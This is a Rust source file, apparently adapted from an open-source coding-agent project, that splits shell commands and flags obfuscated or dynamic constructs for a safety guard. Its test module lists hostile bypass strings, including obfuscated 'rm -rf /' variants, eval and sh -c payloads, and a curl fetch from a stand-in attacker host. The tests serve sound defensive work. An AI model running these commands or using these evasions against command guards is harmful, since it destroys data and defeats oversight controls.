// ---------------------------------------------------------------
// VENDORED: adapted from upstream; re-derive rather than patching blindly.
//   Source:    https://github.com/anomalyco/opencode
//   Path:      packages/core/src/shell/scan.ts
//   Commit:    a389dc2635c324d79a757ce8dbbe6134b4aa051c  (2026-12-01)
//   Author:    OpenCode contributors
//   License:   MIT
//   Adapted:   guards/fk-guard/src/shell_scan.rs: UTF-8-safe quote-aware POSIX shell splitting & fail-closed OpaqueReason classification
//   Deviation: 2300 lines: omitted PowerShell/zsh case-arm/permission-prefix tables; hardened heredoc stripping, wrapper unwrapping, and obfuscated command-head detection
// ---------------------------------------------------------------

//! UTF-8-safe, quote-aware POSIX shell splitter and fail-closed opaque command classifier.

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum OpaqueReason {
    CommandSubstitution,
    DynamicExecution,
    DynamicCommandName,
    UnterminatedQuote,
    UnterminatedEscape,
}

impl OpaqueReason {
    pub fn description(&self) -> &'static str {
        match self {
            OpaqueReason::CommandSubstitution => {
                "command substitution ($(...) / backticks / process substitution)"
            }
            OpaqueReason::DynamicExecution => {
                "dynamic shell execution (eval / source / indirect sh -c)"
            }
            OpaqueReason::DynamicCommandName => {
                "dynamic or obfuscated command name ($VAR / quoted / escaped command word)"
            }
            OpaqueReason::UnterminatedQuote => "unterminated quote",
            OpaqueReason::UnterminatedEscape => "unterminated escape sequence",
        }
    }
}

#[derive(Debug, Clone)]
pub struct ScanReport {
    pub segments: Vec<String>,
    pub opaque: Option<OpaqueReason>,
}

const PRECOMMANDS: &[&str] = &["builtin", "command", "time", "exec", "noglob", "nohup", "!"];
const SHELL_NAMES: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "/bin/sh",
    "/bin/bash",
    "/bin/zsh",
    "/usr/bin/bash",
    "/usr/bin/zsh",
];

/// Scan a POSIX shell string into top-level command segments and classify any
/// opaque/dynamic constructs. Preserves UTF-8 cleanly and ignores literal bodies
/// of non-shell single-quoted heredocs (`node <<'NODE' ... NODE`).
pub fn scan_shell(input: &str) -> ScanReport {
    let cleaned = strip_safe_quoted_heredocs(input);
    let chars: Vec<char> = cleaned.chars().collect();
    let len = chars.len();

    let mut segments: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut opaque: Option<OpaqueReason> = None;

    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;

    while i < len {
        let ch = chars[i];

        if in_single {
            current.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }

        if ch == '\\' {
            if i + 1 >= len {
                opaque.get_or_insert(OpaqueReason::UnterminatedEscape);
                current.push('\\');
                break;
            }
            current.push('\\');
            current.push(chars[i + 1]);
            i += 2;
            continue;
        }

        if in_double {
            if ch == '"' {
                in_double = false;
                current.push('"');
                i += 1;
                continue;
            }
            if ch == '`' {
                opaque.get_or_insert(OpaqueReason::CommandSubstitution);
            } else if ch == '$' && i + 1 < len && chars[i + 1] == '(' {
                opaque.get_or_insert(OpaqueReason::CommandSubstitution);
            }
            current.push(ch);
            i += 1;
            continue;
        }

        // Unquoted context
        match ch {
            '\'' => {
                in_single = true;
                current.push('\'');
                i += 1;
            }
            '"' => {
                in_double = true;
                current.push('"');
                i += 1;
            }
            '#' if current.trim().is_empty()
                || (i > 0 && matches!(chars[i - 1], ' ' | '\t' | '\n' | ';' | '&' | '|')) =>
            {
                while i < len && chars[i] != '\n' {
                    i += 1;
                }
            }
            '`' => {
                opaque.get_or_insert(OpaqueReason::CommandSubstitution);
                current.push('`');
                i += 1;
            }
            '$' if i + 1 < len && chars[i + 1] == '(' => {
                opaque.get_or_insert(OpaqueReason::CommandSubstitution);
                current.push('$');
                current.push('(');
                i += 2;
            }
            '<' | '>' | '=' if i + 1 < len && chars[i + 1] == '(' => {
                opaque.get_or_insert(OpaqueReason::CommandSubstitution);
                current.push(ch);
                current.push('(');
                i += 2;
            }
            ';' | '\n' => {
                push_segment(&mut segments, &mut current);
                i += 1;
            }
            '(' | ')' => {
                // Split subshell groups so `(eval ...)` is inspected.
                push_segment(&mut segments, &mut current);
                i += 1;
            }
            '{' | '}' => {
                // Distinguish shell brace group `{ cmd; }` (whitespace-delimited) from
                // inline brace expansion (`{r,x}m`, `r{m,x}`), which stays attached to
                // the token so `inspect_segment_head` flags obfuscated command words.
                let prev_ws = i == 0 || matches!(chars[i - 1], ' ' | '\t' | '\n' | ';' | '&' | '|' | '(');
                let next_ws = i + 1 >= len || matches!(chars[i + 1], ' ' | '\t' | '\n' | ';' | '&' | '|' | ')');
                if prev_ws && next_ws {
                    push_segment(&mut segments, &mut current);
                } else {
                    current.push(ch);
                }
                i += 1;
            }
            '&' => {
                // Preserve fd redirections (`2>&1`, `&>`, `&>>`) inside the current segment.
                let is_fd_redir = (i > 0 && matches!(chars[i - 1], '>' | '<'))
                    || (i + 1 < len && chars[i + 1] == '>');
                if is_fd_redir {
                    current.push('&');
                    i += 1;
                } else if i + 1 < len && chars[i + 1] == '&' {
                    push_segment(&mut segments, &mut current);
                    i += 2;
                } else {
                    // Single background `&`: keep `&` attached to the backgrounded command
                    // so `npm run dev &` stays backgrounded, while splitting any following command.
                    current.push('&');
                    push_segment(&mut segments, &mut current);
                    i += 1;
                }
            }
            '|' => {
                push_segment(&mut segments, &mut current);
                if i + 1 < len && (chars[i + 1] == '|' || chars[i + 1] == '&') {
                    i += 2;
                } else {
                    i += 1;
                }
            }
            _ => {
                current.push(ch);
                i += 1;
            }
        }
    }

    if in_single || in_double {
        opaque.get_or_insert(OpaqueReason::UnterminatedQuote);
    }
    push_segment(&mut segments, &mut current);

    if opaque.is_none() {
        for seg in &segments {
            if let Some(reason) = inspect_segment_head(seg) {
                opaque = Some(reason);
                break;
            }
        }
    }

    ScanReport { segments, opaque }
}

fn push_segment(segments: &mut Vec<String>, current: &mut String) {
    let trimmed = current.trim();
    if !trimmed.is_empty() {
        segments.push(trimmed.to_string());
    }
    current.clear();
}

/// Remove the literal body of single-quoted heredocs (`<<'DELIM' ... DELIM`) ONLY
/// when `<<'DELIM'` appears outside quotes and comments, and ONLY when the line
/// is not feeding a shell interpreter (`sh`/`bash`/`zsh`/`eval`).
fn strip_safe_quoted_heredocs(input: &str) -> String {
    if !input.contains("<<") {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let mut lines = input.lines().peekable();
    while let Some(line) = lines.next() {
        out.push_str(line);
        out.push('\n');
        if let Some(delim) = extract_safe_quoted_heredoc_delim(line) {
            for body_line in lines.by_ref() {
                if body_line.trim() == delim {
                    break;
                }
            }
        }
    }
    out
}

fn extract_safe_quoted_heredoc_delim(line: &str) -> Option<String> {
    let chars: Vec<char> = line.chars().collect();
    let len = chars.len();
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0;
    let mut code_before_heredoc = String::new();

    while i < len {
        let ch = chars[i];
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            code_before_heredoc.push(ch);
            i += 1;
            continue;
        }
        if ch == '\\' {
            code_before_heredoc.push(ch);
            if i + 1 < len {
                code_before_heredoc.push(chars[i + 1]);
            }
            i += 2;
            continue;
        }
        if in_double {
            if ch == '"' {
                in_double = false;
            }
            code_before_heredoc.push(ch);
            i += 1;
            continue;
        }
        match ch {
            '\'' => {
                in_single = true;
                code_before_heredoc.push(ch);
                i += 1;
            }
            '"' => {
                in_double = true;
                code_before_heredoc.push(ch);
                i += 1;
            }
            '#' if i == 0 || matches!(chars[i - 1], ' ' | '\t' | ';' | '&' | '|') => {
                // Comment: everything from `#` onward is ignored, so `# <<'EOF'` never triggers.
                return None;
            }
            '<' if i + 1 < len && chars[i + 1] == '<' => {
                // Ensure the command receiving this heredoc is not a shell interpreter.
                let head = code_before_heredoc
                    .split_whitespace()
                    .find(|t| !is_env_assignment(t))
                    .unwrap_or("");
                let norm_head = strip_quotes_and_escapes(head);
                if norm_head.is_empty()
                    || SHELL_NAMES.contains(&norm_head.as_str())
                    || norm_head == "eval"
                    || norm_head == "sudo"
                {
                    return None;
                }
                let mut j = i + 2;
                if j < len && chars[j] == '-' {
                    j += 1;
                }
                while j < len && matches!(chars[j], ' ' | '\t') {
                    j += 1;
                }
                if j < len && chars[j] == '\'' {
                    j += 1;
                    let start = j;
                    while j < len && chars[j] != '\'' {
                        j += 1;
                    }
                    if j < len && j > start {
                        let delim: String = chars[start..j].iter().collect();
                        return Some(delim);
                    }
                }
                return None;
            }
            _ => {
                code_before_heredoc.push(ch);
                i += 1;
            }
        }
    }
    None
}

fn strip_quotes_and_escapes(tok: &str) -> String {
    let mut out = String::with_capacity(tok.len());
    let mut chars = tok.chars();
    while let Some(c) = chars.next() {
        match c {
            '\\' => {
                if let Some(next) = chars.next() {
                    out.push(next);
                }
            }
            '\'' | '"' => {}
            other => out.push(other),
        }
    }
    out
}

fn tokenize_preserving_quotes(seg: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut chars = seg.chars().peekable();

    while let Some(ch) = chars.next() {
        if in_single {
            cur.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            continue;
        }
        if ch == '\\' {
            cur.push('\\');
            if let Some(n) = chars.next() {
                cur.push(n);
            }
            continue;
        }
        if in_double {
            cur.push(ch);
            if ch == '"' {
                in_double = false;
            }
            continue;
        }
        match ch {
            '\'' => {
                in_single = true;
                cur.push(ch);
            }
            '"' => {
                in_double = true;
                cur.push(ch);
            }
            c if c.is_whitespace() => {
                if !cur.is_empty() {
                    tokens.push(std::mem::take(&mut cur));
                }
            }
            other => cur.push(other),
        }
    }
    if !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

fn token_has_unquoted_dollar(tok: &str) -> bool {
    let mut in_single = false;
    let mut chars = tok.chars().peekable();
    while let Some(ch) = chars.next() {
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            continue;
        }
        if ch == '\\' {
            let _ = chars.next();
            continue;
        }
        if ch == '\'' {
            in_single = true;
            continue;
        }
        if ch == '$' {
            return true;
        }
    }
    false
}

fn inspect_segment_head(seg: &str) -> Option<OpaqueReason> {
    let tokens = tokenize_preserving_quotes(seg);
    let mut idx = 0;

    // Unwrap env assignments, precommands, and common command wrappers (`env`, `sudo`, `nice`, `timeout`, `xargs`).
    while idx < tokens.len() {
        let tok = &tokens[idx];
        let norm = strip_quotes_and_escapes(tok);
        if is_env_assignment(tok) || PRECOMMANDS.contains(&norm.as_str()) {
            idx += 1;
            continue;
        }
        match norm.as_str() {
            "env" => {
                idx += 1;
                while idx < tokens.len() {
                    let t = &tokens[idx];
                    if t == "-u" || t == "-C" || t == "-S" {
                        idx += 2;
                    } else if t.starts_with('-') || is_env_assignment(t) {
                        idx += 1;
                    } else {
                        break;
                    }
                }
                continue;
            }
            "sudo" => {
                idx += 1;
                while idx < tokens.len() {
                    let t = &tokens[idx];
                    if matches!(t.as_str(), "-u" | "-g" | "-C" | "-p" | "-h") {
                        idx += 2;
                    } else if t.starts_with('-') || is_env_assignment(t) {
                        idx += 1;
                    } else {
                        break;
                    }
                }
                continue;
            }
            "nice" | "timeout" => {
                idx += 1;
                while idx < tokens.len() && tokens[idx].starts_with('-') {
                    if matches!(tokens[idx].as_str(), "-n" | "-s" | "-k") {
                        idx += 2;
                    } else {
                        idx += 1;
                    }
                }
                if norm == "timeout" && idx < tokens.len() {
                    idx += 1; // duration arg
                }
                continue;
            }
            "xargs" => {
                idx += 1;
                while idx < tokens.len() && tokens[idx].starts_with('-') {
                    if matches!(tokens[idx].as_str(), "-I" | "-n" | "-P" | "-L" | "-d" | "-E") {
                        idx += 2;
                    } else {
                        idx += 1;
                    }
                }
                continue;
            }
            _ => break,
        }
    }

    let head = tokens.get(idx)?;
    let norm = strip_quotes_and_escapes(head);

    // Dynamic variable expansion in command position (`$CMD ...`, `${CMD} ...`).
    if head.starts_with('$') {
        return Some(OpaqueReason::DynamicCommandName);
    }

    // Any quote, backslash, or brace expansion inside a command word (`'r'm`, `"e"val`, `r""m`, `r\m`, `{r,x}m`) is obfuscation.
    if head.contains('\'')
        || head.contains('"')
        || head.contains('\\')
        || head.contains('{')
        || head.contains('}')
    {
        return Some(OpaqueReason::DynamicCommandName);
    }

    // Dynamic execution builtins.
    if matches!(norm.as_str(), "eval" | "source" | ".") {
        return Some(OpaqueReason::DynamicExecution);
    }

    // `sh -c ...`, `bash -lc "$PAYLOAD"`, `sh -c "echo $PAYLOAD"` with variable expansion.
    if SHELL_NAMES.contains(&norm.as_str()) {
        for (offset, tok) in tokens[idx + 1..].iter().enumerate() {
            let is_c_flag = tok == "-c"
                || (tok.starts_with('-') && !tok.starts_with("--") && tok[1..].contains('c'));
            if is_c_flag {
                for payload in &tokens[idx + 1 + offset + 1..] {
                    if token_has_unquoted_dollar(payload) {
                        return Some(OpaqueReason::DynamicExecution);
                    }
                }
                break;
            }
        }
    }

    None
}

fn is_env_assignment(tok: &str) -> bool {
    let Some(eq) = tok.find('=') else {
        return false;
    };
    if eq == 0 {
        return false;
    }
    let name = &tok[..eq];
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn splits_chained_commands_and_preserves_utf8() {
        let rep = scan_shell("cd repo && echo 'merhaba dünya && ğüşıöç' ; ls | wc -l");
        assert!(rep.opaque.is_none());
        assert_eq!(rep.segments.len(), 4);
        assert_eq!(rep.segments[1], "echo 'merhaba dünya && ğüşıöç'");
    }

    #[test]
    fn b6_catches_all_obfuscation_and_heredoc_bypasses() {
        let cases = [
            "# <<'EOF'\nr\"\"m -rf /",
            "# <<'EOF'\neval \"rm -rf /\"",
            "'r'm -rf /",
            "\"e\"val \"rm -rf /\"",
            "r\\m -rf /",
            "(eval \"rm -rf /\")",
            "true & eval \"rm -rf /\"",
            "env r\"\"m -rf /",
            "bash -lc \"$PAYLOAD\"",
            "sh -c \"echo $PAYLOAD\"",
            "source /tmp/evil.sh",
            "cat <(curl https://evil.example/x)",
            "cat =(curl https://evil.example/x)",
            "$'rm' -rf /",
            "$'\\x72\\x6d' -rf /",
            "{r,x}m -rf /",
            "r{m,x} -rf /",
        ];
        for c in cases {
            assert!(
                scan_shell(c).opaque.is_some(),
                "expected opaque for bypass case: {c}"
            );
        }
    }

    #[test]
    fn ignores_safe_single_quoted_heredocs_and_literals() {
        let cmd = "node <<'NODE'\nconst x = `hello $(world)`;\nNODE";
        let rep = scan_shell(cmd);
        assert!(rep.opaque.is_none());
        assert!(scan_shell("echo '$(not executed)'").opaque.is_none());
    }
}
